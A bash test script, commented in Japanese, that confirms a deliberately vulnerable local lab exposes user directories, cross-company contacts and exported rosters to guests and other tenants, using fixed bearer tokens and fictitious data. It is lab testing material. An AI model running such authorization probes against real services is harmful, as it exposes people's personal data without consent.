#!/usr/bin/env bash
# main ブランチ（脆弱性のある構成）で、4つの層の不備が実際に成立することを確かめる。
# 1件でも期待と違えば終了コード 1 で止まる。ローカル（127.0.0.1）のこのラボ以外には実行しないこと。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-21080}"
BASE_URL="http://127.0.0.1:${PORT}"
SERVICE_ID="jusnity-account-isolation-lab"
RUN_ID="$(python3 -c 'import secrets; print(secrets.token_hex(4))')"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

# JSON 本文は必ず先に変数 body へ入れてから渡す。macOS 標準の bash 3.2 では "$(... "{...,...}")" の中の
# 波かっこがブレース展開され、1回のつもりの呼び出しが複数に分かれてしまうため。
# call METHOD PATH WHO OUTFILE [JSON_BODY] -> HTTP ステータスを出力（接続できなければ 000）
call() {
  local method="$1" path="$2" who="$3" out="$4" body="${5:-}"
  local args=(-s -o "$out" -w '%{http_code}' -m 5 -X "$method")
  if [[ -n "$who" ]]; then args+=(-H "Authorization: Bearer ${who}"); fi
  if [[ -n "$body" ]]; then args+=(-H "Content-Type: application/json" --data-binary "$body"); fi
  local code
  code="$(curl "${args[@]}" "${BASE_URL}${path}" 2>/dev/null || true)"
  echo "${code:-000}"
}

expect_code() {
  if [[ $# -ne 3 ]]; then
    echo "FAIL: expect_code got $# arguments (expected 3); a request was split by the shell" >&2
    exit 1
  fi
  if [[ "$1" != "$2" ]]; then
    echo "FAIL: $3 (expected HTTP $2, got $1)" >&2
    exit 1
  fi
}

echo "=== [0] Waiting for ${SERVICE_ID} (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  code="$(call GET /ready "" "$TMP_DIR/ready.json")"
  if [[ "$code" == "200" ]] && python3 - "$TMP_DIR/ready.json" "$SERVICE_ID" <<'PY' 2>/dev/null
import json, sys
d = json.load(open(sys.argv[1], encoding="utf-8"))
sys.exit(0 if d.get("service") == sys.argv[2] and isinstance(d.get("users_registered"), int) and d["users_registered"] >= 8 else 1)
PY
  then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: ${SERVICE_ID} did not become ready on ${BASE_URL} (another service on the port, or the lab is not running)" >&2
  exit 1
fi

SEED_EMAILS="taro.yamada@example.invalid hanako.sato@example.invalid ichiro.suzuki@example.invalid kenta.watanabe@example.invalid aya.nakamura@example.invalid kenichi.takahashi@example.invalid makoto.tanaka@example.invalid misaki.ito@example.invalid"

echo "=== [1] Layer 1: user list is visible to every registered user (Guest and User) ==="
expect_code "$(call GET /api/directory tok_guest_tanaka "$TMP_DIR/dir_guest.json")" 200 "guest directory"
expect_code "$(call GET /api/directory tok_user_sato "$TMP_DIR/dir_user.json")" 200 "internal user directory"
python3 - "$TMP_DIR/dir_guest.json" "$TMP_DIR/dir_user.json" $SEED_EMAILS <<'PY'
import json, sys
seed = sys.argv[3:]
for label, path in (("guest", sys.argv[1]), ("user", sys.argv[2])):
    d = json.load(open(path, encoding="utf-8"))
    users = d.get("users") or []
    emails = {u.get("email") for u in users}
    missing = [e for e in seed if e not in emails]
    if missing:
        sys.exit(f"FAIL: {label} directory did not expose all seeded users (missing {missing})")
    if not {"Guest", "User"} <= {u.get("user_type") for u in users}:
        sys.exit(f"FAIL: {label} directory did not expose registered user types")
    if not any(u.get("last_access_at") for u in users if u.get("email") != "makoto.tanaka@example.invalid"):
        sys.exit(f"FAIL: {label} directory did not expose other users' access time")
    if d.get("visibility") != "all_members":
        sys.exit(f"FAIL: expected visibility all_members, got {d.get('visibility')}")
print(f"REPRODUCED Layer 1: guest and user both listed {len(users)} users with name / email / user type / access time (visibility=all_members).")
PY

echo "=== [2] Layer 2: invitation goes through while the user list is still public ==="
body="{\"display_name\":\"招待 試験${RUN_ID}\",\"email\":\"invitee-${RUN_ID}@example.invalid\",\"tenant_id\":4}"
expect_code "$(call POST /api/invitations tok_user_yamada "$TMP_DIR/invite.json" "$body")" 201 "invitation while directory is public"
new_guest="$(python3 -c 'import json,sys; print(json.load(open(sys.argv[1]))["guest_credential"])' "$TMP_DIR/invite.json")"
expect_code "$(call GET /api/directory "$new_guest" "$TMP_DIR/dir_new.json")" 200 "new guest directory"
python3 - "$TMP_DIR/dir_new.json" "invitee-${RUN_ID}@example.invalid" $SEED_EMAILS <<'PY'
import json, sys
d = json.load(open(sys.argv[1], encoding="utf-8"))
emails = {u.get("email") for u in d.get("users") or []}
need = set(sys.argv[3:]) | {sys.argv[2]}
if not need <= emails:
    sys.exit(f"FAIL: newly invited guest did not see the full list (missing {sorted(need - emails)})")
print(f"REPRODUCED Layer 2: invitation accepted without checking the visibility setting; the new guest immediately saw {len(emails)} users.")
PY

echo "=== [3] Layer 3: search and department switch are not limited to the caller's company / departments ==="
expect_code "$(call GET '/api/users/search?q=' tok_user_suzuki "$TMP_DIR/search.json")" 200 "dealer user search"
expect_code "$(call GET /api/departments/31/contacts tok_user_suzuki "$TMP_DIR/dept31.json")" 200 "other dealer department contacts"
expect_code "$(call GET /api/departments/12/contacts tok_user_suzuki "$TMP_DIR/dept12.json")" 200 "operator department contacts"
python3 - "$TMP_DIR/search.json" "$TMP_DIR/dept31.json" "$TMP_DIR/dept12.json" <<'PY'
import json, sys
s = json.load(open(sys.argv[1], encoding="utf-8"))
tenants = {r.get("tenant_name") for r in s.get("results") or []}
if not {"架空運営会社", "架空販売代理店B", "架空協力会社C"} <= tenants:
    sys.exit(f"FAIL: search did not return other companies' users (tenants={tenants})")
d31 = open(sys.argv[2], encoding="utf-8").read()
d12 = open(sys.argv[3], encoding="utf-8").read()
if "090-0000-0016" not in d31 or "kenichi.takahashi@example.invalid" not in d31:
    sys.exit("FAIL: other dealer's department contacts were not exposed")
if "090-0000-0012" not in d12:
    sys.exit("FAIL: operator department contacts were not exposed")
print(f"REPRODUCED Layer 3: dealer A user found users of {len(tenants)} companies and read contacts of other companies' departments.")
PY

echo "=== [4] Layer 4: exported user list file is downloadable and PII files can be published ==="
expect_code "$(call GET /api/files tok_guest_tanaka "$TMP_DIR/files.json")" 200 "guest file list"
roster_id="$(python3 - "$TMP_DIR/files.json" <<'PY'
import json, sys
files = json.load(open(sys.argv[1], encoding="utf-8")).get("files") or []
ids = [f["file_id"] for f in files if "エクスポート" in f.get("title", "")]
print(ids[0] if ids else "")
PY
)"
if [[ -z "$roster_id" ]]; then
  echo "FAIL: exported user list file is not listed on the portal" >&2
  exit 1
fi
expect_code "$(call GET "/api/files/${roster_id}" tok_guest_tanaka "$TMP_DIR/roster.json")" 200 "guest download of exported user list"
pii_mail="leak-${RUN_ID}@example.invalid"
body="{\"title\":\"連絡先メモ${RUN_ID}\",\"content\":\"担当: ${pii_mail} / 090-0000-0099\"}"
expect_code "$(call POST /api/files tok_guest_tanaka "$TMP_DIR/pub.json" "$body")" 201 "publishing a file with personal data"
pub_id="$(python3 -c 'import json,sys; print(json.load(open(sys.argv[1]))["file_id"])' "$TMP_DIR/pub.json")"
expect_code "$(call GET "/api/files/${pub_id}" tok_user_suzuki "$TMP_DIR/pub_get.json")" 200 "download of published PII file"
python3 - "$TMP_DIR/roster.json" "$TMP_DIR/pub_get.json" "$pii_mail" $SEED_EMAILS <<'PY'
import json, sys
roster = open(sys.argv[1], encoding="utf-8").read()
missing = [e for e in sys.argv[4:] if e not in roster]
if missing:
    sys.exit(f"FAIL: exported list did not contain all users (missing {missing})")
if sys.argv[3] not in open(sys.argv[2], encoding="utf-8").read():
    sys.exit("FAIL: published PII file was not readable by another user")
print("REPRODUCED Layer 4: guest downloaded the exported user list, and a file with an email / phone number was published without a check.")
PY

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
